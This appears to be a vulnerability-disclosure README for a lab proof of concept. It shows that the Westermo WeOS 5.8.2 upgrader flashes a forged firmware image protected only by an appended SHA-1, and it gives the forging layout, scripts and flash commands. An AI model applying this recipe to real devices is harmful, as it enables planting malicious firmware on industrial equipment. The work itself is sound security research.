# PoC — Westermo WeOS 5.8.2 (B10-10): forged image accepted and flashed by the vendor upgrader

Everything runs on one host inside QEMU (TCG). The only network is QEMU's user network: the guest reaches
nothing but the fake upgrade server (QEMU's built-in TFTP service rooted at `<work>/tftproot`).

## Files
| File | Purpose |
|---|---|
| `unpack.sh <zip> <work>` | unzip → `ar p` → `tar x` → `unsquashfs` (conda tools: `~/.conda/envs/iotverify/bin`), read-only on the firmware |
| `build_poc.sh <work>` | builds `forged.bin` / `stale.bin`, an attacker `.pkg`, the flash seed, the initramfs (expects the other scripts in `<work>/lab/`) |
| `run_poc.py <work> <out> <tag>` | boots one VM, logs the serial console, stops on `=== B10-10 POC DONE ===` (env `POC_NET=1` adds `tftp=`, `POC_TIMEOUT=<s>`) |
| `mtd-boot` | initramfs PID 1 (Codex recipe): checks the lab, copies the flash seed into QEMU's CFI flash, `switch_root` to the vendor squashfs, starts the PoC stage and `exec /sbin/init` |
| `guest-poc.head` / `guest-poc.body` | the PoC stage: waits for runlevel 3, runs the vendor `/bin/upgrade` three times, reads the partition back |
| `make_shots.py <report_dir> <shot.py>` | renders `image/1..5` from the captured evidence |
| `static_transcript.sh <work>` | the server commands shown in `image/2.png` |
| `tftp_srv.py` | optional stand-alone TFTP server (earlier attempt inside `unshare -Urn`; not needed, see notes) |

## Reproduce
```sh
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
RD=~/FirmwareUpdateAudit/cve_reports/Westermo/WeOS_5.8.2_Redfox_Lynx_Viper_Wolverine__B10-10
mkdir -p $RD/_work/lab && cp $RD/poc/* $RD/_work/lab/            # scratch, delete afterwards
bash $RD/poc/unpack.sh ~/FirmwareUpdateAudit/downloads/batch_10/westermo/westermo_fw_weos_v5_8_2.zip $RD/_work
bash $RD/_work/lab/build_poc.sh $RD/_work                        # ~5 s
mkdir $RD/_work/tftproot && cp $RD/_work/poc/{forged.bin,stale.bin,B10-10.pkg} $RD/_work/tftproot/
POC_NET=1 POC_TIMEOUT=480 python3 $RD/_work/lab/run_poc.py $RD/_work $RD/_work/run poc   # ~2.5 min, one VM
grep -a 'CRC:\|Flashing\|rc=' $RD/_work/run/poc/console.log | tr -d '\r' | cut -c1-120
rm -rf $RD/_work
```

## What is forged
`forged.bin` = the Dagger squashfs of WeOS 5.8.2 with one extra file `boot/POC-B10-10.txt`, rebuilt with
`mksquashfs -all-root -no-xattrs -comp gzip -b 131072`; then `data[0:bytes_used]` + `SHA-1(data)` + zero padding
to 4 KiB — exactly the layout of the vendor file. `stale.bin` is the same with the vendor's original 20-byte
postfix left in place. The digest has to sit at offset `bytes_used` (superblock +40): `mksquashfs` pads its
output past `bytes_used`, and a digest appended at the end of that padding is rejected.

## Guest commands (vendor binaries, unmodified)
```sh
upgrade -b -R Linux_backup 10.0.2.2 forged.bin   # ID: OK, Size: OK, CRC: OK -> Flashing /dev/mtd3, rc=0
upgrade -b -R Linux_backup 10.0.2.2 stale.bin    # CRC: Failed -> Failed verifying file CRC!, rc=45
upgrade -n -b -R Linux_backup 10.0.2.2 stale.bin # --no-checks (= CLI 'force'): CRC failed, flashed anyway
```
`-b` only keeps the VM alive for the read-back. Read-back hashes are taken after `echo 3 > /proc/sys/vm/drop_caches`
because pages of `/dev/mtdblock3` stay cached in the block layer.

## Limits
The `.pkg` chain (pkg-filter → `dpkg -i` → postinst → flash) did not complete in the VM: the package is
downloaded and its postinst runs, but the image is not staged under `/upgrade/Dagger/Standard/`. The Web
upload, `clish` itself and a boot from the forged partition were not driven.
